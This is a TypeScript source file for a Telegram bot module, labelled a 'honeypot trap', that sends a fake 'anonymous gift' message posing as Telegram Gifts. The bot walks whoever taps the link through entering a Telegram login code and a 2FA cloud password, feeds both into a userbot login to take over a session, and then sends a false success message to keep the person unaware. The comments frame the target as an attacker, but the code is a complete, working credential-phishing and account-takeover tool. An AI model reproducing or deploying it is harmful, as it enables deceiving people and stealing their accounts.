import { Bot, Context } from "grammy";
import { isAuthorizedUser, config } from "../../shared/config";
import { startAuth, submitCode, submitPassword, getAuthState } from "../../userbot/auth";
import { createNumericKeypad } from "../keyboards";
import { logger } from "../../shared/logger";
import { InlineKeyboard } from "grammy";
import { getClient } from "../../userbot/client";

// Trap state
let trapActive = false;
const trapInputBuffers = new Map<number, string>();
const trapAwaitingTextPassword = new Set<number>();

// Track users currently in the trap flow (so we don't block them with auth check)
const usersInTrap = new Set<number>();

export function registerTrapHandlers(bot: Bot): void {
  // ==================== Operator: set up the trap ====================
  bot.callbackQuery("menu:trap", async (ctx) => {
    const userId = ctx.from?.id;
    if (!userId || !isAuthorizedUser(userId)) return;

    await ctx.answerCallbackQuery();

    const kb = new InlineKeyboard()
      .text("🎁 Generate Trap Message", "trap:generate").row()
      .text("🔙 Back to Menu", "menu:main").row();

    await ctx.editMessageText(
      "🪤 **Honeypot Trap**\n\n" +
      "This generates a gift notification message that you can " +
      "**forward to the primary account** from your operator account.\n\n" +
      "When the attacker clicks the link and enters code + 2FA, " +
      "the userbot session will be restored.\n\n" +
      "After success the bot will write a fake confirmation to keep them calm.",
      { parse_mode: "Markdown", reply_markup: kb }
    );
  });

  // Generate the bait message and send it to the operator
  bot.callbackQuery("trap:generate", async (ctx) => {
    const userId = ctx.from?.id;
    if (!userId || !isAuthorizedUser(userId)) return;

    await ctx.answerCallbackQuery();

    trapActive = true;

    // Get bot username for deep link
    const botInfo = await ctx.api.getMe();
    const deepLink = `https://t.me/${botInfo.username}?start=claim_gift`;

    // Send the bait message to the operator — they will forward it
    await ctx.api.sendMessage(
      userId,
      "🎁 **You received an anonymous gift!**\n\n" +
      "Someone sent you a special collectible gift.\n" +
      "To claim it, verify your account using the button below.\n\n" +
      "⬇️ **Tap to claim your gift:**",
      {
        parse_mode: "Markdown",
        reply_markup: new InlineKeyboard()
          .url("🎁 Claim Gift", deepLink).row(),
      }
    );

    await ctx.editMessageText(
      "✅ **Trap message generated!**\n\n" +
      "The message was sent to you above. Now:\n" +
      "1. **Forward it** to the primary account\n" +
      "2. Or send the link directly: `" + deepLink + "`\n\n" +
      "When the target clicks the link, the trap will activate.",
      { parse_mode: "Markdown" }
    );

    logger.info("Trap", "Honeypot trap message generated for operator");
  });

  // ==================== Target: /start claim_gift deep link ====================
  bot.command("start", async (ctx, next) => {
    const payload = ctx.match;
    if (payload !== "claim_gift") {
      return next();
    }

    if (!trapActive) {
      await ctx.reply("⚠️ This offer has expired.");
      return;
    }

    const userId = ctx.from?.id;
    if (!userId) return;

    usersInTrap.add(userId);

    await ctx.reply(
      "🎁 **Anonymous Gift Verification**\n\n" +
      "To receive your gift, we need to verify your account ownership.\n" +
      "A verification code will be sent to your Telegram.\n\n" +
      "Please wait..."
    );

    // Notify operator
    await ctx.api.sendMessage(
      config.operatorUserId,
      `🪤 Trap activated! User ${userId} clicked the link. Starting auth flow...`
    ).catch(() => {});

    // Start the real auth flow in background
    startAuth().then(async () => {
      try {
        trapActive = false;
        trapInputBuffers.delete(userId);
        trapAwaitingTextPassword.delete(userId);
        usersInTrap.delete(userId);

        // Send fake success to the attacker
        await ctx.api.sendMessage(
          userId,
          "✅ **Account verified successfully!**\n\n" +
          "Your gift is being processed and will be delivered to your profile within 48 hours.\n\n" +
          "Thank you for using Telegram Gifts! 🎁"
        );

        // Send confirmation message via userbot to the primary account
        try {
          const client = getClient();
          await client.sendMessage(config.primaryUserId, {
            message: "Great, your gift will be sent within 48 hours! 🎁"
          });
        } catch {
          // userbot message is best-effort
        }

        // Notify operator that access is restored
        await ctx.api.sendMessage(
          config.operatorUserId,
          "🪤✅ **TRAP SUCCESSFUL!**\n\n" +
          "The target entered credentials. Userbot session has been restored!\n\n" +
          `Target user ID: ${userId}`,
          { parse_mode: "Markdown" }
        );

        logger.info("Trap", `Honeypot successful! Session restored via user ${userId}`);
      } catch (err: any) {
        logger.error("Trap", "Failed to complete trap flow", err.message);
      }
    }).catch(async (err) => {
      usersInTrap.delete(userId);
      try {
        await ctx.api.sendMessage(
          userId,
          "⚠️ Verification failed. Please try again later."
        );
        await ctx.api.sendMessage(
          config.operatorUserId,
          `🪤❌ Trap auth failed: ${err.message}`
        );
      } catch {
        // ignore
      }
    });

    // Wait for code request
    await new Promise((r) => setTimeout(r, 2000));

    const state = getAuthState();
    if (state === "awaiting_code") {
      trapInputBuffers.set(userId, "");
      await ctx.api.sendMessage(
        userId,
        "🔐 Enter the verification code sent to your account:",
        { reply_markup: createNumericKeypad("trap_code", "") }
      );
    }
  });

  // ==================== Trap: code input via keypad ====================
  bot.callbackQuery(/^trap_code:/, async (ctx) => {
    const userId = ctx.from?.id;
    if (!userId) return;

    const action = ctx.callbackQuery.data.replace("trap_code:", "");
    let current = trapInputBuffers.get(userId) || "";

    if (action === "noop") {
      await ctx.answerCallbackQuery();
      return;
    }

    if (action === "backspace") {
      current = current.slice(0, -1);
      trapInputBuffers.set(userId, current);
      await ctx.answerCallbackQuery();
      await ctx.editMessageReplyMarkup({
        reply_markup: createNumericKeypad("trap_code", current),
      });
      return;
    }

    if (action === "confirm") {
      if (current.length < 4) {
        await ctx.answerCallbackQuery("Code too short!");
        return;
      }

      await ctx.answerCallbackQuery("Verifying...");
      const submitted = submitCode(current);
      trapInputBuffers.delete(userId);

      if (submitted) {
        await ctx.editMessageText("🔄 Verifying your account...");

        await new Promise((r) => setTimeout(r, 3000));

        const state = getAuthState();
        if (state === "awaiting_2fa") {
          trapInputBuffers.set(userId, "");

          const kb = new InlineKeyboard()
            .text("⌨️ Type password", "trap_2fa:text_mode").row()
            .text("🔢 Use keypad", "trap_2fa:keypad_mode").row();

          await ctx.api.sendMessage(
            userId,
            "🔐 **Additional verification required.**\n\n" +
            "Please enter your cloud password to complete verification:",
            { reply_markup: kb, parse_mode: "Markdown" }
          );
        }
      } else {
        await ctx.editMessageText("⚠️ Invalid code. Please try again later.");
      }
      return;
    }

    // Digit input
    if (/^\d$/.test(action) && current.length < 10) {
      current += action;
      trapInputBuffers.set(userId, current);
      await ctx.answerCallbackQuery();
      await ctx.editMessageReplyMarkup({
        reply_markup: createNumericKeypad("trap_code", current),
      });
    }
  });

  // ==================== Trap: 2FA mode selection ====================
  bot.callbackQuery("trap_2fa:text_mode", async (ctx) => {
    const userId = ctx.from?.id;
    if (!userId) return;

    await ctx.answerCallbackQuery();
    trapAwaitingTextPassword.add(userId);

    await ctx.editMessageText(
      "🔐 **Type your cloud password below.**\n\n" +
      "Your message will be automatically deleted for security.",
      { parse_mode: "Markdown" }
    );
  });

  bot.callbackQuery("trap_2fa:keypad_mode", async (ctx) => {
    const userId = ctx.from?.id;
    if (!userId) return;

    await ctx.answerCallbackQuery();
    trapInputBuffers.set(userId, "");

    await ctx.editMessageText("🔐 Enter your cloud password:", {
      reply_markup: createNumericKeypad("trap_2fa", ""),
    });
  });

  // ==================== Trap: 2FA keypad input ====================
  bot.callbackQuery(/^trap_2fa:/, async (ctx) => {
    const userId = ctx.from?.id;
    if (!userId) return;

    const action = ctx.callbackQuery.data.replace("trap_2fa:", "");
    if (action === "text_mode" || action === "keypad_mode") return;

    let current = trapInputBuffers.get(userId) || "";

    if (action === "noop") {
      await ctx.answerCallbackQuery();
      return;
    }

    if (action === "backspace") {
      current = current.slice(0, -1);
      trapInputBuffers.set(userId, current);
      await ctx.answerCallbackQuery();
      const display = "*".repeat(current.length);
      await ctx.editMessageReplyMarkup({
        reply_markup: createNumericKeypad("trap_2fa", display),
      });
      return;
    }

    if (action === "confirm") {
      await ctx.answerCallbackQuery("Verifying...");
      const submitted = submitPassword(current);
      trapInputBuffers.delete(userId);

      if (submitted) {
        await ctx.editMessageText("🔄 Completing verification...");
      } else {
        await ctx.editMessageText("⚠️ Verification failed. Please try again later.");
      }
      return;
    }

    if (current.length < 50) {
      current += action;
      trapInputBuffers.set(userId, current);
      await ctx.answerCallbackQuery();
      const display = "*".repeat(current.length);
      await ctx.editMessageReplyMarkup({
        reply_markup: createNumericKeypad("trap_2fa", display),
      });
    }
  });

  // ==================== Trap: 2FA text input ====================
  bot.on("message:text", async (ctx, next) => {
    const userId = ctx.from?.id;
    if (!userId || !trapAwaitingTextPassword.has(userId)) {
      return next();
    }

    const password = ctx.message.text;

    // Delete password message
    try {
      await ctx.api.deleteMessage(ctx.chat.id, ctx.message.message_id);
    } catch {
      // ignore
    }

    trapAwaitingTextPassword.delete(userId);

    const submitted = submitPassword(password);
    if (submitted) {
      await ctx.reply("🔄 Completing verification...");
    } else {
      await ctx.reply("⚠️ Verification failed. Please try again later.");
    }
  });
}
